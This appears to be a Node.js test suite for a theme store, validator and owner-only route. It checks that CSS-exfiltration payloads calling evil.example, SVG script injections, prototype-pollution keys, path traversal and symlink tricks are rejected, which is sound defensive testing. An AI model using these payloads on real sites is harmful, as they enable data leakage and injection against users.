// Theme B1: shared schema guards, Host external-theme store and owner route.
import test from 'node:test'
import assert from 'node:assert/strict'
import { EventEmitter } from 'node:events'
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'
import themeConfig from '../theme.config.js'
import { validateTheme, validateThemeConfig, validateCustomCss } from '../src/themes/schema.js'
import { createThemesStore, ThemeStoreError } from '../src/themes/store.js'
import { createThemesHandler } from '../src/themes/route.js'
import { MAX_THEME_FILE_BYTES } from '../src/themes/store.js'

const root = join(dirname(fileURLToPath(import.meta.url)), '..')
const clientSource = readFileSync(join(root, 'client.js'), 'utf8')
const builtInIds = [...themeConfig.themes.map((theme) => theme.id), ...Object.keys(themeConfig.legacyThemeIds ?? {})]
const defaults = themeConfig.design.defaults
const baseTheme = () => { const theme = structuredClone(themeConfig.themes[0]); theme.id = 'custom-ocean'; return theme }
const owner = { principal: { kind: 'owner' }, signal: { aborted: false } }
const guest = { principal: { kind: 'user' }, signal: { aborted: false } }
const makeStore = (options = {}) => {
  const dir = mkdtempSync(join(tmpdir(), 'oh-my-jing-themes-'))
  return { dir, store: createThemesStore({ dir, builtInIds, designDefaults: defaults, ...options }) }
}
const makeReq = (method = 'GET', body = '', headers = {}) => {
  const req = new EventEmitter()
  req.method = method
  req.headers = headers
  req.complete = true
  req.resume = () => {}
  setImmediate(() => {
    if (body !== '') req.emit('data', Buffer.from(body))
    req.emit('end')
  })
  return req
}
const makeRes = () => ({
  headersSent: false, status: 0, headers: null, body: null,
  writeHead(status, headers) { this.status = status; this.headers = headers },
  end(body) { this.body = body === undefined ? '' : body.toString() },
})
const callRoute = async (handler, method, url, payload, peer, headers = {}) => {
  const res = makeRes()
  const body = payload === undefined ? '' : (typeof payload === 'string' ? payload : JSON.stringify(payload))
  const req = makeReq(method, body, { 'content-type': 'application/json', ...headers })
  req.url = url
  await handler(req, res, peer)
  return { status: res.status, body: res.body === '' ? null : JSON.parse(res.body), headers: res.headers }
}

test('shared theme schema rejects the preflight bypasses and resource abuse', () => {
  assert.doesNotThrow(() => validateThemeConfig(themeConfig))
  const valid = baseTheme()
  assert.doesNotThrow(() => validateTheme(valid, { designDefaults: defaults }))
  const custom = baseTheme()
  custom.customCss = 'body { color: red }'
  assert.throws(() => validateTheme(custom, { designDefaults: defaults }), (error) => error.code === 'custom-css-unsupported')
  assert.doesNotThrow(() => validateTheme(custom, { designDefaults: defaults, allowCustomCss: true }))
  for (const badCss of [
    '@import url("https://evil.example/x.css");',
    '@property --x { syntax: "<color>"; inherits: true; initial-value: red; }',
    '@keyframes leak { from { opacity: 0 } to { opacity: 1 } }',
    ':scope { background: url("https://evil.example/x.png"); }',
    'a { color: u\\72l("https://evil.example/x.png"); }',
    'a { color: red; } } body { display: none; } a {',
    ':scope { background: url("data:image/svg+xml;base64,PHN2Zz4="); }',
    ':scope { background: url("data:image/svg+xml,%3Csvg%3E%3Cstyle%3E@import%20url%28https://evil.example/a.css%29%3C/style%3E%3C/svg%3E"); }',
    ':scope { color: red; /* unterminated',
    '.a { background: url(data:image/svg+xml,/*); } } html { --escaped-root: 1; background: url(https://evil.example/leak.png); } .dsh-jing-settings { display: none !important; } @property --pwn { syntax: "<color>"; initial-value: rgb(1,2,3); } .b { x: url(data:image/svg+xml,*/); }',
    ':scope::before { content: url("data:image/svg+xml,%3Csvg/%3E")url("https://evil.example/leak.png"); }',
    ':scope { --x: url("data:image/svg+xml,")url(x/*); background-image: url("https://evil.example/leak-bg.png"); } @keyframes pwn { from { opacity: 0; } to { opacity: 1; } } :scope { --y: url(x*/); }',
  ]) {
    const theme = baseTheme(); theme.customCss = badCss
    assert.throws(() => validateTheme(theme, { designDefaults: defaults, allowCustomCss: true }), (error) => error.code === 'invalid-custom-css' || error.code === 'custom-css-too-large', badCss)
    assert.equal(validateCustomCss.length >= 1, true)
  }
  assert.doesNotThrow(() => validateCustomCss(':scope { background: rgb(1, 2, 3); @media (prefers-color-scheme: dark) { color: white; } }'))
  assert.doesNotThrow(() => validateCustomCss(':scope { --x: myurl(foo); --y: --url(bar); --z: 0url(baz); }'))
  assert.throws(() => validateCustomCss('a { content: "' + 'x'.repeat(66000) + '"; }'), (error) => error.code === 'custom-css-too-large')
  const proto = JSON.parse(JSON.stringify(baseTheme()))
  Object.defineProperty(proto, '__proto__', { value: { polluted: true }, enumerable: true })
  assert.throws(() => validateTheme(proto, { designDefaults: defaults }), (error) => error.code === 'invalid-theme')
  for (const bad of [
    'url("data:image/svg+xml,%3Cscript%3Ealert(1)%3C/script%3E\')',
    'url("data:image/svg+xml,%3Cscript%3Ealert(1)%3C/script%3E',
    'url(data:image/svg+xml,%3Cscript%3Ealert(1)%3C/script%3E)',
    'url(https://example.com/x.css)',
  ]) {
    const theme = baseTheme()
    theme.styles.light['--bad'] = bad
    assert.throws(() => validateTheme(theme, { designDefaults: defaults }), (error) => error.code === 'invalid-style' || error.code === 'invalid-svg', bad)
  }
  const unknown = baseTheme()
  unknown.extra = true
  assert.throws(() => validateTheme(unknown, { designDefaults: defaults }), (error) => error.code === 'invalid-theme')
  const unknownStyle = baseTheme()
  unknownStyle.styles.extra = {}
  assert.throws(() => validateTheme(unknownStyle, { designDefaults: defaults }), (error) => error.code === 'invalid-theme')
  const bigSwatch = baseTheme()
  bigSwatch.swatch = Array.from({ length: 9 }, () => '#111111')
  assert.throws(() => validateTheme(bigSwatch, { designDefaults: defaults }), (error) => error.code === 'invalid-theme')
  const designUnknown = baseTheme()
  designUnknown.design = { codeBlock: { bogus: 1 } }
  assert.throws(() => validateTheme(designUnknown, { designDefaults: defaults }))
  const designArray = baseTheme()
  designArray.design = { dock: { cacheHitStops: Array.from({ length: 65 }, (_value, index) => index) } }
  assert.throws(() => validateTheme(designArray, { designDefaults: defaults }))
})

test('theme store writes envelopes, lists sorted valid themes and isolates bad files', async () => {
  const { dir, store } = makeStore()
  try {
    assert.deepEqual(await store.list(), { themes: [], errors: [] })
    const theme = baseTheme()
    const saved = await store.import(theme)
    assert.equal(saved.id, 'custom-ocean')
    const file = join(dir, 'custom-ocean.json')
    const envelope = JSON.parse(readFileSync(file, 'utf8'))
    assert.equal(envelope.schemaVersion, 1)
    assert.equal(envelope.theme.id, 'custom-ocean')
    assert.equal(statSync(file).mode & 0o777, 0o600)
    assert.equal(statSync(dir).mode & 0o777, 0o700)
    assert.equal(readdirSync(dir).some((name) => name.endsWith('.tmp')), false)
    const second = baseTheme(); second.id = 'alpha-theme'
    await store.import(second)
    const listed = await store.list()
    assert.deepEqual(listed.themes.map((entry) => entry.id), ['alpha-theme', 'custom-ocean'])
    assert.deepEqual(listed.errors, [])
    await assert.rejects(() => store.import(theme), (error) => error instanceof ThemeStoreError && error.status === 409 && error.code === 'theme-exists')
    const reserved = baseTheme(); reserved.id = 'sapphire'
    await assert.rejects(() => store.import(reserved), (error) => error.status === 400 && error.code === 'reserved-id')
    const legacyReserved = baseTheme(); legacyReserved.id = 'deepseek'
    await assert.rejects(() => store.import(legacyReserved), (error) => error.status === 400 && error.code === 'reserved-id')
    const imported = baseTheme(); imported.id = 'import'
    await assert.rejects(() => store.import(imported), (error) => error.status === 400 && error.code === 'reserved-id')
    const mismatch = baseTheme(); mismatch.id = 'other-id'
    await assert.rejects(() => store.put('custom-ocean', mismatch), (error) => error.status === 400 && error.code === 'id-mismatch')
    const updated = baseTheme(); updated.name = { zh: '海蓝', en: 'Ocean' }
    assert.equal((await store.put('custom-ocean', updated)).name.zh, '海蓝')
    assert.equal(JSON.parse(readFileSync(file, 'utf8')).theme.name.zh, '海蓝')
    writeFileSync(join(dir, 'broken.json'), '{bad json', { mode: 0o600 })
    writeFileSync(join(dir, 'wrong-name.json'), JSON.stringify({ schemaVersion: 1, updatedAt: null, theme: { ...baseTheme(), id: 'mismatch' } }), { mode: 0o600 })
    const afterBad = await store.list()
    assert.deepEqual(afterBad.themes.map((entry) => entry.id), ['alpha-theme', 'custom-ocean'])
    assert.equal(afterBad.errors.length, 2)
    assert.ok(afterBad.errors.every((entry) => !JSON.stringify(entry).includes(dir)))
    await assert.rejects(() => store.delete('missing'), (error) => error.status === 404)
    await store.delete('custom-ocean')
    assert.equal(readdirSync(dir).includes('custom-ocean.json'), false)
    await assert.rejects(() => store.delete('sapphire'), (error) => error.status === 400 && error.code === 'reserved-id')
    await assert.rejects(() => store.delete('deepseek'), (error) => error.status === 400 && error.code === 'reserved-id')
  } finally { rmSync(dir, { recursive: true, force: true }) }
})

test('theme store enforces limits and rejects sym linked theme files', async () => {
  const { dir, store } = makeStore({ maxThemes: 3 })
  const target = join(dir, 'target.json')
  try {
    const big = baseTheme()
    for (let index = 0; index < 20; index += 1) big.styles.light[`--large-${index}`] = 'a'.repeat(19000)
    await assert.rejects(() => store.import(big), (error) => error.status === 413)
    writeFileSync(target, '{"schemaVersion":1,"updatedAt":null,"theme":{}}', { mode: 0o600 })
    symlinkSync(target, join(dir, 'linked.json'))
    const listed = await store.list()
    assert.equal(listed.themes.length, 0)
    assert.equal(listed.errors.some((entry) => entry.file === 'linked.json'), true)
    await assert.rejects(() => store.delete('linked'), (error) => error.status === 500)
    const one = baseTheme(); await store.import(one)
    const two = baseTheme(); two.id = 'second'
    await assert.rejects(() => store.import(two), (error) => error.status === 409 && error.code === 'too-many-themes')
  } finally { rmSync(dir, { recursive: true, force: true }) }
})

test('theme route enforces owner, paths, methods, limits and structured errors', async () => {
  const { dir, store } = makeStore()
  try {
    const handler = createThemesHandler(store)
    assert.equal((await callRoute(handler, 'GET', '/oh-my-jing/themes', undefined, guest)).status, 403)
    assert.equal((await callRoute(handler, 'GET', '/oh-my-jing/themes', undefined, undefined)).status, 403)
    assert.equal((await callRoute(handler, 'GET', '/oh-my-jing/themes', undefined, { ...owner, signal: { aborted: true } })).status, 403)
    const empty = await callRoute(handler, 'GET', '/oh-my-jing/themes', undefined, owner)
    assert.equal(empty.status, 200)
    assert.deepEqual(empty.body.themes, [])
    const noType = await callRoute(handler, 'POST', '/oh-my-jing/themes/import', baseTheme(), owner, { 'content-type': 'text/plain' })
    assert.equal(noType.status, 415)
    const imported = await callRoute(handler, 'POST', '/oh-my-jing/themes/import', baseTheme(), owner)
    assert.equal(imported.status, 200)
    assert.equal(imported.body.theme.id, 'custom-ocean')
    assert.equal((await callRoute(handler, 'POST', '/oh-my-jing/themes/import', baseTheme(), owner)).status, 409)
    const customCss = baseTheme(); customCss.customCss = ':scope { --dsh-jing-probe: rgb(4, 5, 6); }'
    const customRes = await callRoute(handler, 'POST', '/oh-my-jing/themes/import', { ...customCss, id: 'with-css' }, owner)
    assert.equal(customRes.status, 200)
    assert.match(customRes.body.theme.customCss, /:scope/)
    const badCss = baseTheme(); badCss.id = 'bad-css'; badCss.customCss = '@import url("https://evil.example/x.css");'
    const badCssRes = await callRoute(handler, 'POST', '/oh-my-jing/themes/import', badCss, owner)
    assert.equal(badCssRes.status, 400)
    assert.equal(badCssRes.body.error, 'invalid-custom-css')
    const tooBigCss = baseTheme(); tooBigCss.id = 'too-big-css'; tooBigCss.customCss = 'a { content: "' + 'x'.repeat(66000) + '"; }'
    const tooBigRes = await callRoute(handler, 'POST', '/oh-my-jing/themes/import', tooBigCss, owner)
    assert.equal(tooBigRes.status, 413)
    assert.equal(tooBigRes.body.error, 'custom-css-too-large')
    const badJson = await callRoute(handler, 'POST', '/oh-my-jing/themes/import', '{bad', owner)
    assert.equal(badJson.status, 400)
    assert.equal(badJson.body.error, 'invalid-json')
    const proto = await callRoute(handler, 'POST', '/oh-my-jing/themes/import', '{"__proto__":{"x":1}}', owner)
    assert.equal(proto.status, 400)
    assert.equal(proto.body.error, 'forbidden-key')
    assert.equal((await callRoute(handler, 'GET', '/oh-my-jing/themes/custom-ocean', undefined, owner)).status, 404)
    assert.equal((await callRoute(handler, 'GET', '/oh-my-jing/themes/../etc', undefined, owner)).status, 404)
    assert.equal((await callRoute(handler, 'GET', '/oh-my-jing/themes/%2e%2e', undefined, owner)).status, 404)
    assert.equal((await callRoute(handler, 'PATCH', '/oh-my-jing/themes/custom-ocean', {}, owner)).status, 405)
    assert.equal((await callRoute(handler, 'POST', '/oh-my-jing/themes', baseTheme(), owner)).status, 405)
    const updated = baseTheme(); updated.name = { zh: '新海', en: 'New Ocean' }
    const put = await callRoute(handler, 'PUT', '/oh-my-jing/themes/custom-ocean', updated, owner)
    assert.equal(put.status, 200)
    assert.equal(put.body.theme.name.zh, '新海')
    { const missing = baseTheme(); missing.id = 'missing'; assert.equal((await callRoute(handler, 'PUT', '/oh-my-jing/themes/missing', missing, owner)).status, 404) }
    const huge = await callRoute(handler, 'POST', '/oh-my-jing/themes/import', { ...baseTheme(), id: 'huge', pad: 'x'.repeat(MAX_THEME_FILE_BYTES + 1) }, owner)
    assert.equal(huge.status, 413)
    const del = await callRoute(handler, 'DELETE', '/oh-my-jing/themes/custom-ocean', undefined, owner)
    assert.equal(del.status, 200)
    assert.equal(del.body.deleted, 'custom-ocean')
    assert.equal((await callRoute(handler, 'DELETE', '/oh-my-jing/themes/custom-ocean', undefined, owner)).status, 404)
  } finally { rmSync(dir, { recursive: true, force: true }) }
})

test('theme store rejects a symlinked themes directory for list/import/put/delete', async () => {
  const base = mkdtempSync(join(tmpdir(), 'oh-my-jing-themes-dir-'))
  const victim = join(base, 'victim')
  const dir = join(base, 'themes')
  try {
    mkdirSync(victim, { recursive: true })
    writeFileSync(join(victim, 'keepme.json'), JSON.stringify({ schemaVersion: 1, updatedAt: null, theme: baseTheme() }), { mode: 0o600 })
    symlinkSync(victim, dir)
    const store = createThemesStore({ dir, builtInIds, designDefaults: defaults })
    await assert.rejects(() => store.list(), (error) => error.status === 500 && error.code === 'invalid-themes-dir')
    const theme = baseTheme(); theme.id = 'keepme'
    await assert.rejects(() => store.import(theme), (error) => error.status === 500 && error.code === 'invalid-themes-dir')
    await assert.rejects(() => store.put('keepme', theme), (error) => error.status === 500 && error.code === 'invalid-themes-dir')
    await assert.rejects(() => store.delete('keepme'), (error) => error.status === 500 && error.code === 'invalid-themes-dir')
    assert.equal(existsSync(join(victim, 'keepme.json')), true)
  } finally { rmSync(base, { recursive: true, force: true }) }
})

test('theme store rejects malformed envelopes and SVG style/@import payloads', async () => {
  const { dir, store } = makeStore()
  try {
    const good = baseTheme()
    const badStyle = baseTheme(); badStyle.id = 'svg-style'
    badStyle.styles.light['--x'] = 'url("data:image/svg+xml,%3Csvg%3E%3Cstyle%3E@import%20url%28https://evil.example/a.css%29%3C/style%3E%3C/svg%3E")'
    await assert.rejects(() => store.import(badStyle), (error) => error.status === 400 && (error.code === 'invalid-svg' || error.code === 'invalid-style'))
    await assert.rejects(() => store.import({ schemaVersion: 2, theme: good }), (error) => error.status === 400 && error.code === 'unsupported-schema')
    await assert.rejects(() => store.import({ ...good, extra: 1 }), (error) => error.code === 'invalid-theme' || error.code === 'invalid-envelope')
    const proto = JSON.parse('{"schemaVersion":1,"updatedAt":null,"theme":null,"__proto__":{"polluted":true}}')
    await assert.rejects(() => store.import(proto), (error) => error.status === 400 && error.code === 'forbidden-key')
    process.env.THEME_TEST_UNUSED = ''
  } finally { rmSync(dir, { recursive: true, force: true }) }
})

test('client external-theme validator rejects bypass negatives', () => {
  const start = clientSource.indexOf('    // @theme-client-validation:start')
  const end = clientSource.indexOf('    // @theme-client-validation:end')
  assert.ok(start >= 0 && end > start)
  const merge = (base, override) => {
    if (override === undefined) return base
    if (Array.isArray(base) || Array.isArray(override)) return override
    if (base !== null && typeof base === 'object' && override !== null && typeof override === 'object') {
      const out = { ...base }
      for (const [key, value] of Object.entries(override)) if (value !== undefined) out[key] = key in base ? merge(base[key], value) : value
      return out
    }
    return override
  }
  const resolveDesign = (theme) => merge(themeConfig.design.defaults, theme?.design)
  const runtime = new Function('THEME_ID_PATTERN', 'BUILTIN_THEME_IDS', 'RESERVED_THEME_IDS', 'resolveDesign', `${clientSource.slice(start, end)}; return { isSafeExternalTheme, sanitizeExternalTheme, customCssError }`)(
    /^[a-z0-9][a-z0-9_-]{0,47}$/, new Set(builtInIds), new Set(builtInIds), resolveDesign,
  )
  const base = baseTheme()
  assert.equal(runtime.isSafeExternalTheme(base), true)
  const enc = baseTheme(); enc.styles.runningIcon = { kind: 'mask', mask: 'data:image/svg+xml,%3Cscript%3Ealert(1)%3C/script%3E', animation: 'dsh-jing-icon-float 2.6s ease-in-out infinite' }
  assert.equal(runtime.isSafeExternalTheme(enc), false)
  const quote = baseTheme(); quote.styles.runningIcon = { kind: 'mask', mask: 'data:image/svg+xml,<svg/>") foo("bar', animation: 'dsh-jing-icon-float 2.6s ease-in-out infinite' }
  assert.equal(runtime.isSafeExternalTheme(quote), false)
  const reserved = baseTheme(); reserved.id = 'import'
  assert.equal(runtime.isSafeExternalTheme(reserved), false)
  const legacyReserved = baseTheme(); legacyReserved.id = 'deepseek'
  assert.equal(runtime.isSafeExternalTheme(legacyReserved), false)
  const badDesign = baseTheme(); badDesign.design = { motion: { rowEnterMs: 0, rowEnterEase: 'not-an-easing' } }
  assert.equal(runtime.isSafeExternalTheme(badDesign), false)
  const badDock = baseTheme(); badDock.design = { dock: { cacheHitStops: [99, 95] } }
  assert.equal(runtime.isSafeExternalTheme(badDock), false)
  const bubble = baseTheme(); bubble.styles.bubble = { light: Object.fromEntries(Array.from({ length: 200 }, (_value, index) => [`--x-${index}`, '1px'])), dark: {} }
  assert.equal(runtime.isSafeExternalTheme(bubble), false)
  const withCss = baseTheme(); withCss.customCss = ':scope { --dsh-jing-probe: rgb(1, 2, 3); }'
  assert.equal(runtime.isSafeExternalTheme(withCss), true)
  assert.equal(runtime.customCssError(':scope { --x: myurl(foo); --y: --url(bar); --z: 0url(baz); }'), null)
  assert.equal(runtime.sanitizeExternalTheme(withCss).customCss, withCss.customCss)
  const badCssTheme = baseTheme(); badCssTheme.customCss = '@import url("https://evil.example/x.css");'
  assert.equal(runtime.isSafeExternalTheme(badCssTheme), false)
  const sanitized = runtime.sanitizeExternalTheme(badCssTheme)
  assert.equal(sanitized.id, badCssTheme.id)
  assert.equal(Object.hasOwn(sanitized, 'customCss'), false)
  for (const badCss of [
    '@import url("https://evil.example/x.css");',
    '@property --x { syntax: "<color>"; }',
    '@keyframes leak { from { opacity: 0 } }',
    ':scope { background: url("https://evil.example/x.png"); }',
    'a { color: u\\72l("https://evil.example/x.png"); }',
    'a { color: red; } } body { display: none; } a {',
    ':scope { background: url("data:image/svg+xml;base64,PHN2Zz4="); }',
    ':scope { color: red; /* unterminated',
    '.a { background: url(data:image/svg+xml,/*); } } html { --escaped-root: 1; background: url(https://evil.example/leak.png); } .dsh-jing-settings { display: none !important; } @property --pwn { syntax: "<color>"; initial-value: rgb(1,2,3); } .b { x: url(data:image/svg+xml,*/); }',
    ':scope::before { content: url("data:image/svg+xml,%3Csvg/%3E")url("https://evil.example/leak.png"); }',
    ':scope { --x: url("data:image/svg+xml,")url(x/*); background-image: url("https://evil.example/leak-bg.png"); } @keyframes pwn { from { opacity: 0; } to { opacity: 1; } } :scope { --y: url(x*/); }',
  ]) assert.notEqual(runtime.customCssError(badCss), null, badCss)
})

test('client themeErr dictionary covers Host/schema error codes', () => {
  const keys = new Set([...clientSource.matchAll(/'themeErr\.([a-z0-9-]+)':/g)].map((match) => match[1]))
  for (const code of ['invalid-theme', 'custom-css-unsupported', 'invalid-custom-css', 'custom-css-too-large', 'reserved-id', 'theme-exists', 'id-mismatch', 'theme-not-found', 'not-found', 'payload-too-large', 'theme-too-large', 'too-many-themes', 'invalid-svg', 'invalid-style', 'invalid-name', 'invalid-design', 'forbidden-key', 'invalid-id', 'unsupported-schema', 'invalid-envelope', 'invalid-json', 'request-aborted', 'unsupported-media-type', 'method-not-allowed', 'forbidden', 'theme-error']) {
    assert.equal(keys.has(code), true, `missing themeErr.${code}`)
  }
})
